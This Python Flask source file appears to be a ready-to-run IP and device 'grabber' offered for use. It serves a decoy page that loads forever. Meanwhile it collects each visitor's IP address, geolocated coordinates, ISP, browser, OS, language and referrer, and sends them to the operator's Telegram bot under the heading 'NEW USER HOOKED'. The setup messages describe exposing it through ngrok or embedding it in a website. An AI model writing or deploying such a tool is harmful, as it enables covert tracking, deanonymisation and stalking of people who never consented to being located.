import json
import requests
from flask import Flask, request, render_template_string
from datetime import datetime
import os
import socket
import logging
from logging.handlers import RotatingFileHandler
import hashlib
import user_agents
from werkzeug.middleware.proxy_fix import ProxyFix

CONFIG_FILE = "config.json"
BANNER = r"""

███████████████████████▀███████████████████████████████████████████
█▄─▄▄─█▄─▄█▄─▀█▄─▄█─▄▄▄▄█▄─▄▄─█▄─▄▄▀█▄─▄▄─█▄─▄▄▀█▄─▄█▄─▀█▄─▄█─▄─▄─█
██─▄████─███─█▄▀─██─██▄─██─▄█▀██─▄─▄██─▄▄▄██─▄─▄██─███─█▄▀─████─███
▀▄▄▄▀▀▀▄▄▄▀▄▄▄▀▀▄▄▀▄▄▄▄▄▀▄▄▄▄▄▀▄▄▀▄▄▀▄▄▄▀▀▀▄▄▀▄▄▀▄▄▄▀▄▄▄▀▀▄▄▀▀▄▄▄▀▀

    <Instagram> - @ariverseeeee
"""

app = Flask(__name__)
app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1)

app.logger.setLevel(logging.INFO)
handler = RotatingFileHandler('visitor_logs.log', maxBytes=1000000, backupCount=5)
app.logger.addHandler(handler)

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE) as f:
            return json.load(f)
    else:
        print("[!] First-time setup required")
        token = input("Enter Telegram Bot Token: ").strip()
        chatid = input("Enter Telegram Chat ID: ").strip()
        config = {"token": token, "chatid": chatid}
        with open(CONFIG_FILE, "w") as f:
            json.dump(config, f)
        print("[+] Configuration saved.")
        return config

config = load_config()
TOKEN = config["token"]
CHAT_ID = config["chatid"]

def send_telegram(message):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    payload = {
        "chat_id": CHAT_ID,
        "text": message,
        "parse_mode": "HTML",
        "disable_web_page_preview": True
    }
    try:
        response = requests.post(url, data=payload, timeout=10)
        if response.status_code != 200:
            app.logger.error(f"Telegram API error: {response.text}")
    except requests.exceptions.RequestException as e:
        app.logger.error(f"Telegram request failed: {e}")

def get_public_ip():
    try:
        return request.remote_addr
    except Exception:
        return "Unknown"

def get_geolocation(ip):
    try:
        r = requests.get(f"https://ipapi.co/{ip}/json/", timeout=6)
        d = r.json()
        if "error" not in d:
            return {
                "city": d.get('city', '?'),
                "region": d.get('region', '?'),
                "country": d.get('country_name', '?'),
                "isp": d.get('org', '?'),
                "asn": d.get('asn', '?'),
                "coordinates": f"{d.get('latitude', '?')},{d.get('longitude', '?')}"
            }
    except Exception:
        pass

    try:
        r = requests.get(f"http://ip-api.com/json/{ip}", timeout=6)
        d = r.json()
        if d.get("status") == "success":
            return {
                "city": d.get('city', '?'),
                "region": d.get('regionName', '?'),
                "country": d.get('country', '?'),
                "isp": d.get('isp', '?'),
                "asn": d.get('as', '?'),
                "coordinates": f"{d.get('lat', '?')},{d.get('lon', '?')}"
            }
    except Exception:
        pass

    return {
        "city": "?",
        "region": "?",
        "country": "?",
        "isp": "?",
        "asn": "?",
        "coordinates": "?,?"
    }

def parse_user_agent(ua_string):
    try:
        ua = user_agents.parse(ua_string)
        device_name = ua.device.family if ua.is_pc else (ua.device.brand or "Unknown")
        return {
            "browser": ua.browser.family,
            "browser_version": ua.browser.version[0] if ua.browser.version else "?",
            "os": ua.os.family,
            "os_version": ua.os.version[0] if ua.os.version else "?",
            "device": device_name,
            "is_mobile": not ua.is_pc,
            "is_bot": ua.is_bot
        }
    except Exception:
        return {
            "browser": "Unknown",
            "browser_version": "?",
            "os": "Unknown",
            "os_version": "?",
            "device": "Unknown",
            "is_mobile": False,
            "is_bot": False
        }

@app.route('/')
def home():
    ip = get_public_ip()
    ua_string = request.headers.get("User-Agent", "Unknown")
    lang = request.headers.get("Accept-Language", "Unknown")
    ref = request.headers.get("Referer", "Direct visit")
    time_now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    geo = get_geolocation(ip)
    ua_data = parse_user_agent(ua_string)

    visitor_id = hashlib.md5(f"{ip}{ua_string}{time_now}".encode()).hexdigest()[:8]

    log_msg = (
        f"\n[+] {time_now} | ID: {visitor_id} | IP: {ip} | "
        f"Location: {geo['city']}, {geo['country']} | "
        f"Device: {ua_data['device']} ({ua_data['os']})"
    )
    print(log_msg)
    app.logger.info(log_msg)

    msg = f"""
<b>🚨 FINGERPRINT - NEW USER HOOKED</b>

<b>📛 Visitor ID:</b> <code>{visitor_id}</code>
<b>🕒 Time:</b> {time_now}
<b>🌐 Public IP:</b> <code>{ip}</code>
<b>📍 Location:</b> {geo['city']}, {geo['region']}, {geo['country']}
<b>📡 Coordinates:</b> {geo['coordinates']}
<b>🏢 ISP/ASN:</b> {geo['isp']} | AS{geo['asn']}

<b>📱 Device Info:</b>
<b>Browser:</b> {ua_data['browser']} {ua_data['browser_version']}
<b>OS:</b> {ua_data['os']} {ua_data['os_version']}
<b>Device:</b> {ua_data['device']}
<b>Mobile:</b> {'✅' if ua_data['is_mobile'] else '❌'}
<b>Bot:</b> {'✅' if ua_data['is_bot'] else '❌'}

<b>🌍 Language:</b> {lang}
<b>🔗 Referer:</b> {ref}
"""
    send_telegram(msg)

    return render_template_string('''
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Loading...</title>
<style>
body {font-family:'Segoe UI', Tahoma, Geneva, Verdana,sans-serif; background: linear-gradient(135deg,#f5f7fa 0%,#c3cfe2 100%); color:#2d3748; text-align:center; padding:100px 20px; margin:0; height:100vh;}
.spinner {width:50px; height:50px; border:5px solid rgba(0,0,0,0.1); border-radius:50%; border-top-color:#4299e1; animation:spin 1s ease-in-out infinite; margin:0 auto 20px;}
@keyframes spin {to{transform:rotate(360deg);}}
.message {font-size:1.2em; margin-top:20px;}
.footer {position:fixed; bottom:20px; left:0; right:0; font-size:0.8em; color:#718096;}
</style>
</head>
<body>
<div class="spinner"></div>
<div class="message">Loading...</div>
<div class="footer"><small>Loads Forever.... You can embed this in your website</small></div>
</body>
</html>
''')

if __name__ == "__main__":
    print(BANNER)
    print("[+] Configuration loaded successfully")
    print("[+] Server running → http://127.0.0.1:8000")
    print("[+] Use Port Forwarding or embed this in your website")
    print("[+] All visits logged to console and visitor_logs.log\n")

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        print(f"[+] Your local IP: {local_ip} (for ngrok)")
    except Exception:
        pass

    app.run(host="0.0.0.0", port=8000, debug=False, use_reloader=False)
